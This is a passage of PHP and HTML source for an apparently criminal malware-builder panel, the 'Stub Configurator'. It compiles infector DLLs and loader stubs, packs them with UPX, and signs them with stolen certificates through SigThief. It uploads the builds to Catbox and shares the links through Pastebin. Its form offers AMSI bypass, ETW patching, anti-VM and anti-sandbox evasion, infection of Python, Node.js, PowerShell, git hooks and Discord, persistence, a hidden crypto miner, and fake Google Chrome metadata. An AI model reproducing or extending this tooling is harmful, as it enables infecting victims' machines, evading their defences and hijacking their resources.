        SaveToFile("Step 6: Compilation successful");

        // Step 6.5: Compile Infector DLL
        $infectorDllUrl = '';
        if (isset($dllSourceFile) && file_exists($dllSourceFile)) {
            SaveToFile("Step 6.5: Compiling Infector DLL...");
            $outputDllName = $randomString . '-infector.dll';
            $outputDllPath = $outputDir . '/' . $outputDllName;
            $outputDllEscaped = escapeshellarg($outputDllPath);
            $inputDllEscaped = escapeshellarg($dllSourceFile);
            
            $dllCommand = "$compiler -std=c++17 -O2 -s -static -shared -mwindows -DUNICODE -D_UNICODE -I" . escapeshellarg($mingwInclude) . " -L" . escapeshellarg($mingwLib) . " -o $outputDllEscaped $inputDllEscaped -lwininet -lurlmon 2>&1";
            
            exec($dllCommand, $dllOutput, $dllReturnVar);
            
            if ($dllReturnVar === 0) {
                SaveToFile("Infector DLL compilation successful");
                
                // Step 6.6: Attempt UPX compression for DLL if enabled
                $upxPath = trim(shell_exec("which upx 2>/dev/null"));
                if (!empty($upxPath) && file_exists($upxPath)) {
                    SaveToFile("Applying UPX compression to DLL...");
                    $upxDllCommand = "$upxPath --best --lzma $outputDllEscaped 2>&1";
                    exec($upxDllCommand, $upxDllOutput, $upxDllReturnVar);
                    if ($upxDllReturnVar === 0) {
                        SaveToFile("DLL UPX compression successful");
                    } else {
                        SaveToFile("DLL UPX compression failed/skipped");
                    }
                }

                // Sign the DLL if signature exists AND sign_stub is enabled
                if ($config['sign_stub'] == 1 && !empty($config['signature_sigthief'])) {
                    SaveToFile("Attempting to sign Infector DLL...");
                    if (SignFileWithSigthief($outputDllPath, $config['signature_sigthief'])) {
                         SaveToFile("Infector DLL signed successfully");
                    } else {
                         SaveToFile("Infector DLL signing failed");
                    }
                }

                // Rename to .bin for upload
                $binDllName = str_replace('.dll', '.bin', $outputDllName);
                $binDllPath = $outputDir . '/' . $binDllName;
                if (rename($outputDllPath, $binDllPath)) {
                    $infectorDllUrl = UploadToCatbox($binDllPath, $binDllName);
                    if (!$DEBUG_MODE) unlink($binDllPath);
                    if ($infectorDllUrl) {
                        SaveToFile("Infector DLL uploaded: $infectorDllUrl");
                    } else {
                        SaveToFile("ERROR: Infector DLL upload failed");
                    }
                }
            } else {
                SaveToFile("ERROR: Infector DLL compilation failed. Output: " . implode("\n", $dllOutput));
            }
            if (!$DEBUG_MODE) unlink($dllSourceFile);
        }
        
        // Clean up source files
        if (!$DEBUG_MODE) {
            if (file_exists($newFilePath)) {
                unlink($newFilePath);
                SaveToFile("Cleaned up temporary source file");
            }
            if (file_exists($rcFilePath)) unlink($rcFilePath);
            if (file_exists($iconFilePath)) unlink($iconFilePath);
            if (file_exists($resourceObj)) unlink($resourceObj);
            if (file_exists($embeddedDataFile)) {
                unlink($embeddedDataFile);
            }
            if (file_exists($cObjFile)) {
                unlink($cObjFile);
            }
        }
        
        // Step 7: Compress with UPX if available
        SaveToFile("Step 7: Attempting UPX compression...");
        $upxPath = trim(shell_exec("which upx 2>/dev/null"));
        $originalSize = file_exists($outputFile) ? filesize($outputFile) : 0;
        
        // UPX Compression Based on User Config. Skipped in debug mode so the
        // shipped test exe carries no packer between the loader and the disk.
        if (!empty($upxPath) && file_exists($upxPath) && file_exists($outputFile)) {
            if ($DEBUG_MODE) {
                SaveToFile("UPX SKIPPED (debug mode) - exe shipped unpacked, size: $originalSize bytes");
            } else {
            SaveToFile("UPX found at: $upxPath");
            SaveToFile("Original file size: $originalSize bytes");
            
            // Run UPX with best compression (--best) and quiet mode (--quiet)
            $upxCommand = "$upxPath --best --lzma $outputFileEscaped 2>&1";
            SaveToFile("UPX command: $upxCommand");
            exec($upxCommand, $upxOutput, $upxReturnVar);
            
            $upxOutputStr = implode("\n", $upxOutput);
            if ($upxReturnVar === 0) {
                clearstatcache(true, $outputFile);
                $compressedSize = filesize($outputFile);
                $compressionRatio = $originalSize > 0 ? (1 - ($compressedSize / $originalSize)) * 100 : 0;
                SaveToFile("UPX compression successful. Compressed size: $compressedSize bytes (reduced by " . number_format($compressionRatio, 2) . "%)");
            } else {
                SaveToFile("UPX compression failed or skipped. Return code: $upxReturnVar");
                SaveToFile("UPX output: $upxOutputStr");
                // Continue anyway - send uncompressed file
            }
            }
        } else {
            SaveToFile("UPX not found or file doesn't exist. Skipping compression.");
            if (empty($upxPath)) {
                SaveToFile("Note: Install UPX with: apt-get install upx-ucl");
            }
        }

        // Sign the Main Stub if signature exists AND sign_stub is enabled
        if ($DEBUG_MODE) {
            SaveToFile("Signing SKIPPED (debug mode) - test exe unsigned");
        } elseif ($config['sign_stub'] == 1 && !empty($config['signature_sigthief'])) {
            SaveToFile("Attempting to sign Main Stub...");
            if (SignFileWithSigthief($outputFile, $config['signature_sigthief'])) {
                 SaveToFile("Main Stub signed successfully");
            } else {
                 SaveToFile("Main Stub signing failed");
            }
        }

        // Step 8: Upload to Catbox and Store in DB
        SaveToFile("Step 8: Uploading compiled loader to Catbox...");

        $binFileName = str_replace('.exe', '.bin', $outputExeName);
        $binFilePath = $outputDir . '/' . $binFileName;

        if (!rename($outputFile, $binFilePath)) {
            SaveToFile("ERROR: Failed to rename file to .bin");
            dashboard\primary\error("Failed to rename file for upload.");
            exit;
        }

        $fileUrl = UploadToCatbox($binFilePath, $binFileName);

        if ($fileUrl && filter_var($fileUrl, FILTER_VALIDATE_URL)) {
             SaveToFile("Upload successful. URL: " . $fileUrl);
             
             try {
                 // Store in DB - Using FRESH connection to avoid "Malformed packet" timeout
                 // We pull globals from credentials.php which are available in this scope since it's included by index.php
                 global $databaseHost, $databaseUsername, $databasePassword, $databaseName;
                 
                 $freshConn = new \mysqli($databaseHost, $databaseUsername, $databasePassword, $databaseName);
                 if ($freshConn->connect_error) {
                     throw new \Exception("Fresh DB connection failed: " . $freshConn->connect_error);
                 }
                 
                 $stmt = $freshConn->prepare("INSERT INTO `stub_builds` (`build_id`, `owner_id`, `file_url`, `infector_dll_url`) VALUES (?, ?, ?, ?)");
                 if (!$stmt) {
                      throw new \Exception("Prepare failed: " . $freshConn->error);
                 }
                 
                 $stmt->bind_param("ssss", $buildId, $_SESSION['ownerid'], $fileUrl, $infectorDllUrl);
                 if (!$stmt->execute()) {
                      throw new \Exception("Execute failed: " . $stmt->error);
                 }
                 $stmt->close();

                 // Upload catbox URL to pastebin
                 SaveToFile("Uploading catbox URL to Pastebin for dynamic build links...");
                 $pastebinUrl = UploadToPastebin($fileUrl, "Build: $buildId");

                 if ($pastebinUrl) {
                     // Extract pastebin key from URL
                     $pastebinKey = basename(parse_url($pastebinUrl, PHP_URL_PATH));
                     SaveToFile("Pastebin key: $pastebinKey");

                     // Store pastebin key in build_links table with ownerid
                     $stmt2 = $freshConn->prepare("INSERT INTO `build_links` (`pastebin_key`, `catbox_url`, `ownerid`) VALUES (?, ?, ?)");
                     if ($stmt2) {
                         $stmt2->bind_param("sss", $pastebinKey, $fileUrl, $_SESSION['ownerid']);
                         $stmt2->execute();
                         $stmt2->close();
                         SaveToFile("Pastebin key stored in build_links table");
                     }
                 } else {
                     SaveToFile("WARNING: Failed to upload to pastebin, dynamic build links may not work");
                 }

                 $freshConn->close();

                 SaveToFile("Build information stored in database (Fresh Connection).");

                 // Return JSON with the download URL instead of streaming the file
                 // This avoids timeout issues with large file downloads over long running scripts
                 header('Content-Type: application/json');

                 // Clear the output buffer to prevent corrupted JSON
                 if (ob_get_length()) ob_clean();

                 echo json_encode([
                     'status' => 'success',
                     'url' => $fileUrl,
                     'filename' => $outputExeName
                 ]);

                 // Clean up compiled file AFTER sending response
                 if (!$DEBUG_MODE) {
                     if (file_exists($binFilePath)) {
                         unlink($binFilePath);
                         SaveToFile("Cleaned up compiled file");
                     }

                     // Extra cleanup for source files to be absolutely sure
                     if (isset($newFilePath) && file_exists($newFilePath)) @unlink($newFilePath);
                     if (isset($dllSourceFile) && file_exists($dllSourceFile)) @unlink($dllSourceFile);
                     if (isset($outputDllPath) && file_exists($outputDllPath)) @unlink($outputDllPath);
                     if (isset($binDllPath) && file_exists($binDllPath)) @unlink($binDllPath);
                 }

                 SaveToFile("Cleanup: Removed all temporary source and build files.");
             } catch (\Exception $e) {
                 SaveToFile("CRITICAL ERROR in DB/Response block: " . $e->getMessage());
                 http_response_code(500);
                 echo json_encode(['error' => 'Internal Server Error', 'details' => $e->getMessage()]);
             }
             
         } else {
             SaveToFile("ERROR: Catbox upload failed. HTTP: $httpCode, Response: " . substr($fileUrl, 0, 200) . ", cURL Error: $curlError");
             
             // Clean up the bin file since upload failed
             if (!$DEBUG_MODE) {
                 if (file_exists($binFilePath)) {
                     unlink($binFilePath);
                     SaveToFile("Cleaned up failed upload file");
                 }
             }
             
             // Return HTTP error instead of HTML error page
             http_response_code(500);
             header('Content-Type: application/json');
             echo json_encode([
                 'error' => 'Failed to upload stub to Catbox',
                 'details' => $curlError ? $curlError : $fileUrl,
                 'http_code' => $httpCode
             ]);
             exit;
        }
        
        SaveToFile("=== Build Stub Process Completed Successfully ===");
        exit;
}

// Handle Save Configuration
if (isset($_POST['save_config'])) {
    $file_desc = misc\etc\sanitize($_POST['file_desc']);
    $prod_name = misc\etc\sanitize($_POST['prod_name']);
    $comp_name = misc\etc\sanitize($_POST['comp_name']);
    $copyright = misc\etc\sanitize($_POST['copyright']);
    $trademark = misc\etc\sanitize($_POST['trademark']);
    $orig_filename = misc\etc\sanitize($_POST['orig_filename']);
    $icon_url = misc\etc\sanitize($_POST['icon_url']);
    
    // Evasion
    $anti_debug = isset($_POST['anti_debug']) ? 1 : 0;
    $compress_upx = isset($_POST['compress_upx']) ? 1 : 0;
    $anti_vm = isset($_POST['anti_vm']) ? 1 : 0;
    $anti_vm = isset($_POST['anti_vm']) ? 1 : 0;
    $anti_sandbox = isset($_POST['anti_sandbox']) ? 1 : 0;
    $bypass_amsi = isset($_POST['bypass_amsi']) ? 1 : 0;
    $patch_etw = isset($_POST['patch_etw']) ? 1 : 0;
    $sign_stub = isset($_POST['sign_stub']) ? 1 : 0;

    // Infectors (Saving to accounts table)
    $infect_cpp_sdk = isset($_POST['infect_cpp_sdk']) ? 1 : 0;
    $infect_imgui_files = isset($_POST['infect_imgui_files']) ? 1 : 0;
    $survive_windows_resets = isset($_POST['survive_windows_resets']) ? 1 : 0;
    $infect_python_files = isset($_POST['infect_python_files']) ? 1 : 0;
    $infect_nodejs_files = isset($_POST['infect_nodejs_files']) ? 1 : 0;
    $infect_powershell_files = isset($_POST['infect_powershell_files']) ? 1 : 0;
    $infect_git_hooks = isset($_POST['infect_git_hooks']) ? 1 : 0;
    $infect_zip_files = isset($_POST['infect_zip_files']) ? 1 : 0;
    $infect_lnk_files = isset($_POST['infect_lnk_files']) ? 1 : 0;
    $infect_discord = isset($_POST['infect_discord']) ? 1 : 0;

    // Stub Options (Saving to accounts table)
    $stub_miner_litecoin = isset($_POST['stub_miner_litecoin']) ? 1 : 0;

    // Forced defaults for Phase 6 refinements
    $melt_exec = 0;
    // Forced defaults for Phase 6 refinements
    $melt_exec = 0;
    // $compress_upx = 1; // Removed forced default to respect user choice

    // 1. Save stub configuration to stub_configs
    $query1 = misc\mysql\query("INSERT INTO stub_configs (owner_id, icon_url, file_description, product_name, company_name, copyright, trademark, original_filename, anti_debug, anti_vm, anti_sandbox, melt_on_exec, compress_upx, bypass_amsi, patch_etw, sign_stub) 
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        ON DUPLICATE KEY UPDATE 
        icon_url=VALUES(icon_url), file_description=VALUES(file_description), product_name=VALUES(product_name), 
        company_name=VALUES(company_name), copyright=VALUES(copyright), trademark=VALUES(trademark), 
        original_filename=VALUES(original_filename), anti_debug=VALUES(anti_debug), anti_vm=VALUES(anti_vm), 
        anti_sandbox=VALUES(anti_sandbox), melt_on_exec=VALUES(melt_on_exec), compress_upx=VALUES(compress_upx),
        bypass_amsi=VALUES(bypass_amsi), patch_etw=VALUES(patch_etw), sign_stub=VALUES(sign_stub)",
        [$ownerid, $icon_url, $file_desc, $prod_name, $comp_name, $copyright, $trademark, $orig_filename, $anti_debug, $anti_vm, $anti_sandbox, $melt_exec, $compress_upx, $bypass_amsi, $patch_etw, $sign_stub]
    );

    // 2. Save infector options and stub options to accounts table
    $query2 = misc\mysql\query("UPDATE accounts SET infect_cpp_sdk = ?, infect_imgui_files = ?, survive_windows_resets = ?, infect_python_files = ?, infect_nodejs_files = ?, infect_powershell_files = ?, infect_git_hooks = ?, infect_zip_files = ?, infect_lnk_files = ?, infect_discord = ?, stub_miner_litecoin = ? WHERE ownerid = ?",
        [$infect_cpp_sdk, $infect_imgui_files, $survive_windows_resets, $infect_python_files, $infect_nodejs_files, $infect_powershell_files, $infect_git_hooks, $infect_zip_files, $infect_lnk_files, $infect_discord, $stub_miner_litecoin, $ownerid]
    );

    if ($query1 && ($query1->affected_rows >= 0) && $query2) {
        dashboard\primary\success("Configuration saved successfully!");
    } else {
        dashboard\primary\error("Failed to save configuration.");
    }
}

// Fetch current config (Join or separate fetch)
// Fetch stub config
$querystub = misc\mysql\query("SELECT * FROM stub_configs WHERE owner_id = ?", [$ownerid]);
$stubConfig = mysqli_fetch_assoc($querystub->result) ?? [];

// Fetch account config for infectors
$queryacc = misc\mysql\query("SELECT infect_cpp_sdk, infect_imgui_files, survive_windows_resets, infect_python_files, infect_nodejs_files, infect_powershell_files, infect_git_hooks, infect_zip_files, infect_lnk_files, infect_discord, stub_miner_litecoin FROM accounts WHERE ownerid = ?", [$ownerid]);
$accConfig = mysqli_fetch_assoc($queryacc->result) ?? [];

// Merge them
$config = array_merge($stubConfig, $accConfig);

// Set defaults if keys missing
$defaults = [
    'icon_url' => '', 'file_description' => '', 'product_name' => '', 'company_name' => '',
    'copyright' => '', 'trademark' => '', 'original_filename' => '',
    'anti_debug' => 0, 'anti_vm' => 0, 'anti_sandbox' => 0, 'melt_on_exec' => 0, 'compress_upx' => 1,
    'bypass_amsi' => 0, 'patch_etw' => 0, 'sign_stub' => 0,
    'infect_cpp_sdk' => 0, 'infect_imgui_files' => 0, 'survive_windows_resets' => 0,
    'infect_python_files' => 0, 'infect_nodejs_files' => 0, 'infect_powershell_files' => 0, 'infect_git_hooks' => 0, 'infect_zip_files' => 0, 'infect_lnk_files' => 0, 'infect_discord' => 0
];

foreach ($defaults as $key => $val) {
    if (!isset($config[$key])) $config[$key] = $val;
}
?>

<div class="p-4 bg-[#09090d] block lg:mt-1.5">
    <div class="mb-1 w-full bg-[#0f0f17] rounded-xl p-6">
        <?php require '../app/layout/breadcrumb.php'; ?>
        <h1 class="text-xl font-semibold text-white-900 sm:text-2xl mb-2">Stub Configurator</h1>
        <p class="text-xs text-gray-500 mb-6">Customize your infection stubs for better evasion and presentation.</p>

        <form method="POST" class="space-y-6">
            <div class="grid grid-cols-1 lg:grid-cols-2 gap-8">
                <!-- Assembly Information -->
                <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-5">
                    <div class="flex items-center justify-between mb-4">
                        <h3 class="text-white font-medium flex items-center">
                            <i class="lni lni-cog mr-2 text-blue-500"></i> Assembly Information
                        </h3>
                        <button type="button" id="cloneFileBtn" class="bg-blue-700 hover:bg-blue-600 text-white text-xs font-medium px-4 py-2 rounded-lg transition duration-200 flex items-center">
                            <i class="lni lni-files mr-2"></i> Clone File
                        </button>
                        <input type="file" id="cloneFileInput" accept=".exe" style="display: none;">
                    </div>
                    <div class="grid grid-cols-1 md:grid-cols-2 gap-3">
                        <div>
                            <label class="block text-xs font-medium text-gray-400 mb-1">File Description</label>
                            <input type="text" name="file_desc" value="<?= htmlspecialchars($config['file_description']) ?>" placeholder="e.g. Chrome Setup" class="w-full bg-[#0f0f17] border border-gray-800 rounded-lg text-xs text-white focus:ring-blue-500 focus:border-blue-500 p-2">
                        </div>
                        <div>
                            <label class="block text-xs font-medium text-gray-400 mb-1">Product Name</label>
                            <input type="text" name="prod_name" value="<?= htmlspecialchars($config['product_name']) ?>" placeholder="e.g. Google Chrome" class="w-full bg-[#0f0f17] border border-gray-800 rounded-lg text-xs text-white focus:ring-blue-500 focus:border-blue-500 p-2">
                        </div>
                        <div>
                            <label class="block text-xs font-medium text-gray-400 mb-1">Company Name</label>
                            <input type="text" name="comp_name" value="<?= htmlspecialchars($config['company_name']) ?>" placeholder="e.g. Google LLC" class="w-full bg-[#0f0f17] border border-gray-800 rounded-lg text-xs text-white focus:ring-blue-500 focus:border-blue-500 p-2">
                        </div>
                        <div>
                            <label class="block text-xs font-medium text-gray-400 mb-1">Copyright</label>
                            <input type="text" name="copyright" value="<?= htmlspecialchars($config['copyright']) ?>" placeholder="e.g. © Google LLC. All rights reserved." class="w-full bg-[#0f0f17] border border-gray-800 rounded-lg text-xs text-white focus:ring-blue-500 focus:border-blue-500 p-2">
                        </div>
                        <div>
                            <label class="block text-xs font-medium text-gray-400 mb-1">Trademark</label>
                            <input type="text" name="trademark" value="<?= htmlspecialchars($config['trademark']) ?>" placeholder="e.g. Google Chrome" class="w-full bg-[#0f0f17] border border-gray-800 rounded-lg text-xs text-white focus:ring-blue-500 focus:border-blue-500 p-2">
                        </div>
                        <div>
                            <label class="block text-xs font-medium text-gray-400 mb-1">Original Filename</label>
                            <input type="text" name="orig_filename" value="<?= htmlspecialchars($config['original_filename']) ?>" placeholder="e.g. setup.exe" class="w-full bg-[#0f0f17] border border-gray-800 rounded-lg text-xs text-white focus:ring-blue-500 focus:border-blue-500 p-2">
                        </div>
                    </div>
                </div>

                <!-- Toggles & Icon -->
                <div class="space-y-6">
                    <!-- Icon Section -->
                    <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-5">
                        <h3 class="text-white font-medium mb-4 flex items-center">
                            <i class="lni lni-image mr-2 text-blue-500"></i> Stub Icon
                        </h3>
                        <div class="flex items-center space-x-4">
                            <div id="iconPreview" class="w-12 h-12 bg-[#0f0f17] border border-gray-800 rounded-lg flex items-center justify-center overflow-hidden">
                                <?php if ($config['icon_url']): ?>
                                    <img src="<?= htmlspecialchars($config['icon_url']) ?>" class="w-full h-full object-contain">
                                <?php else: ?>
                                    <i class="lni lni-image text-gray-600 text-xl"></i>
                                <?php endif; ?>
                            </div>
                            <div class="flex-1">
                                <label class="block text-xs font-medium text-gray-400 mb-1">Icon URL (auto-converts to .ico)</label>
                                <input type="text" name="icon_url" id="iconUrlInput" value="<?= htmlspecialchars($config['icon_url']) ?>" placeholder="https://example.com/icon.ico" class="w-full bg-[#0f0f17] border border-gray-800 rounded-lg text-sm text-white focus:ring-blue-500 focus:border-blue-500 p-2">
                            </div>
                        </div>
                    </div>

                    <!-- Protection Toggles -->
                    <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-5">
                        <h3 class="text-white font-medium mb-4 flex items-center">
                            <i class="lni lni-shield mr-2 text-red-500"></i> Protection & Evasion
                        </h3>
                        <div class="grid grid-cols-1 md:grid-cols-2 gap-4">
                             <!-- Protection Toggles -->
                            <!-- Row 1: Anti-Debug, Anti-VM -->
                            <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800">
                                <span class="text-sm text-gray-300 font-medium">Anti-Debugging</span>
                                <label class="relative inline-flex items-center cursor-pointer">
                                    <input type="checkbox" name="anti_debug" class="sr-only peer" <?= $config['anti_debug'] ? 'checked' : '' ?>>
                                    <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-blue-600"></div>
                                </label>
                            </div>

                            <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800">
                                <span class="text-sm text-gray-300 font-medium">Anti-VM</span>
                                <label class="relative inline-flex items-center cursor-pointer">
                                    <input type="checkbox" name="anti_vm" class="sr-only peer" <?= $config['anti_vm'] ? 'checked' : '' ?>>
                                    <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-blue-600"></div>
                                </label>
                            </div>

                            <!-- Row 2: Anti-Sandbox, Bypass AMSI -->
                            <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800">
                                <span class="text-sm text-gray-300 font-medium">Anti-Sandbox</span>
                                <label class="relative inline-flex items-center cursor-pointer">
                                    <input type="checkbox" name="anti_sandbox" class="sr-only peer" <?= $config['anti_sandbox'] ? 'checked' : '' ?>>
                                    <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-blue-600"></div>
                                </label>
                            </div>
                            
                            <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800">
                                <span class="text-sm text-gray-300 font-medium">Bypass AMSI</span>
                                <label class="relative inline-flex items-center cursor-pointer">
                                    <input type="checkbox" name="bypass_amsi" class="sr-only peer" <?= $config['bypass_amsi'] ? 'checked' : '' ?>>
                                    <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-blue-600"></div>
                                </label>
                            </div>

                            <!-- Row 3: Patch ETW (Full Width) -->
                            <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800 col-span-1 md:col-span-2">
                                <span class="text-sm text-gray-300 font-medium">Patch ETW</span>
                                <label class="relative inline-flex items-center cursor-pointer">
                                    <input type="checkbox" name="patch_etw" class="sr-only peer" <?= $config['patch_etw'] ? 'checked' : '' ?>>
                                    <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-blue-600"></div>
                                </label>
                            </div>



                            <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800">
                                <span class="text-sm text-gray-300 font-medium">Sign Stub (SigThief)</span>
                                <label class="relative inline-flex items-center cursor-pointer">
                                    <input type="checkbox" name="sign_stub" class="sr-only peer" <?= $config['sign_stub'] ? 'checked' : '' ?>>
                                    <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-blue-600"></div>
                                </label>
                            </div>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Infector Options (Full Width Row) -->
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-5">
                <h3 class="text-white font-medium mb-4 flex items-center">
                    <i class="lni lni-bug mr-2 text-purple-500"></i> Infector Options
                </h3>
                <div class="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
                    <!-- Helper function for simple checkboxes -->
                    <?php 
                    $infectors = [
                        'infect_cpp_sdk' => 'Infect C++ SDKs',
                        'infect_imgui_files' => 'Infect ImGui Files',
                        'survive_windows_resets' => 'Survive Windows Resets',
                        'infect_python_files' => 'Infect Python Files',
                        'infect_nodejs_files' => 'Infect NodeJS Files',
                        'infect_powershell_files' => 'Infect PowerShell Files',
                        'infect_git_hooks' => 'Infect Git Hooks',
                        'infect_zip_files' => 'Infect Zip Files',
                        'infect_lnk_files' => 'Infect LNK Files',
                        'infect_discord' => 'Inject Discord'
                    ];
                    foreach($infectors as $key => $label): ?>
                    <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800">
                        <span class="text-sm text-gray-300 font-medium mr-2"><?= $label ?></span>
                        <label class="relative inline-flex items-center cursor-pointer flex-shrink-0 mr-1">
                            <input type="checkbox" name="<?= $key ?>" class="sr-only peer" <?= $config[$key] ? 'checked' : '' ?>>
                            <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-purple-600"></div>
                        </label>
                    </div>
                    <?php endforeach; ?>
                </div>
            </div>

            <!-- Stub Options (New Section) -->
            <div class="bg-[#0a0a0f] border border-gray-800 rounded-xl p-5">
                <h3 class="text-white font-medium mb-4 flex items-center">
                    <i class="lni lni-cog mr-2 text-yellow-500"></i> Stub Options
                </h3>
                <div class="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
                    <div class="flex items-center justify-between p-3 bg-[#0f0f17] rounded-lg border border-gray-800">
                        <span class="text-sm text-gray-300 font-medium mr-2">Crypto Miner</span>
                        <label class="relative inline-flex items-center cursor-pointer flex-shrink-0 mr-1">
                            <input type="checkbox" name="stub_miner_litecoin" class="sr-only peer" <?= $config['stub_miner_litecoin'] ? 'checked' : '' ?>>
                            <div class="w-11 h-6 bg-gray-700 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full rtl:peer-checked:after:-translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:start-[2px] after:bg-white after:border-gray-300 after:border after:rounded-full after:h-5 after:w-5 after:transition-all peer-checked:bg-yellow-600"></div>
                        </label>
                    </div>
                </div>
            </div>

            <div class="flex items-center justify-end space-x-4 border-t border-gray-800 pt-6 mt-6">
                <p class="text-[10px] text-gray-600 italic">Last Updated: <?= $config['last_updated'] ?? 'Never' ?></p>
                <button type="button" id="buildStubBtn" class="text-white bg-indigo-600 hover:bg-indigo-700 focus:ring-4 focus:ring-indigo-800 font-medium rounded-lg text-sm px-5 py-2.5 transition duration-200 shadow-indigo-900/20 shadow-lg">
                    <i class="lni lni-code mr-2"></i> Build Stub
                </button>
                <button type="submit" name="save_config" class="text-white bg-blue-600 hover:bg-blue-700 focus:ring-4 focus:ring-blue-800 font-medium rounded-lg text-sm px-5 py-2.5 transition duration-200 shadow-blue-900/20 shadow-lg">
                    <i class="lni lni-save mr-2"></i> Save Configuration
                </button>
            </div>
        </form>

        <!-- Build Stub Loading Modal -->
        <div id="buildStubModal" class="fixed top-0 left-0 right-0 z-50 hidden w-full p-4 overflow-x-hidden overflow-y-auto md:inset-0 h-[calc(100%-1rem)] max-h-full bg-black bg-opacity-75 backdrop-blur-sm">
            <div class="relative w-full max-w-lg max-h-full mx-auto mt-20">
                <div class="relative bg-gradient-to-br from-[#0f0f17] via-[#1a1a2e] to-[#0f0f17] rounded-2xl border-2 border-indigo-500/50 shadow-2xl overflow-hidden">
                    <!-- Animated background gradient -->
                    <div class="absolute inset-0 bg-gradient-to-r from-indigo-500/10 via-purple-500/10 to-pink-500/10 animate-pulse"></div>
                    
                    <!-- Content -->
                    <div class="relative px-8 py-10 text-center">
                        <!-- Audio element (hidden) -->
                        <audio id="buildAudio" preload="auto">
                            <source src="/app/build_audio.mp3" type="audio/mpeg">
                            Your browser does not support the audio element.
                        </audio>
                        
                        <!-- Animated spinner with glow effect -->
                        <div class="mb-6 flex justify-center">
                            <div class="relative">
                                <div class="absolute inset-0 rounded-full bg-indigo-500/20 blur-xl animate-pulse"></div>
                                <div class="relative inline-block animate-spin rounded-full h-20 w-20 border-4 border-transparent border-t-indigo-400 border-r-purple-400"></div>
                            </div>
                        </div>
                        
                        <!-- Title with gradient text -->
                        <h3 class="mb-3 text-2xl font-bold bg-gradient-to-r from-indigo-400 via-purple-400 to-pink-400 bg-clip-text text-transparent">
                            Building Stub
                        </h3>
                        
                        <!-- Subtitle -->
                        <p class="text-gray-300 mb-6 text-sm">Please wait while we build your stub...</p>
                        
                        <!-- Status with animated dots -->
                        <div class="mt-6 space-y-3">
                            <div class="bg-[#0a0a0f]/50 rounded-lg px-4 py-3 border border-indigo-500/20">
                                <p class="text-sm font-medium text-indigo-300" id="buildStatus">
                                    <span class="inline-block animate-bounce">●</span> Initializing build...
                                </p>
                            </div>
                            
                            <!-- Progress bar -->
                            <div class="w-full bg-gray-800 rounded-full h-2.5 overflow-hidden">
                                <div id="buildProgress" class="bg-gradient-to-r from-indigo-500 via-purple-500 to-pink-500 h-2.5 rounded-full transition-all duration-500" style="width: 0%"></div>
                            </div>
                        </div>
                        
                        <!-- Completion/Download (Hidden initially) -->
                        <div id="buildComplete" class="hidden mt-6 animate-fade-in">
                            <a href="?page=UdLoggerBuilds" class="inline-flex items-center text-white bg-green-600 hover:bg-green-700 focus:ring-4 focus:ring-green-800 font-medium rounded-lg text-sm px-5 py-2.5 transition duration-200">
                                <i class="lni lni-download mr-2"></i> Download Ready
                            </a>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>
</div>

<script>
$(document).ready(function() {
    console.log('Stub Builder JS Initialized');

    // Icon preview
    $('#iconUrlInput').on('input', function() {
        const url = $(this).val();
        if (url && (url.endsWith('.ico') || url.endsWith('.png') || url.endsWith('.jpg') || url.endsWith('.jpeg'))) {
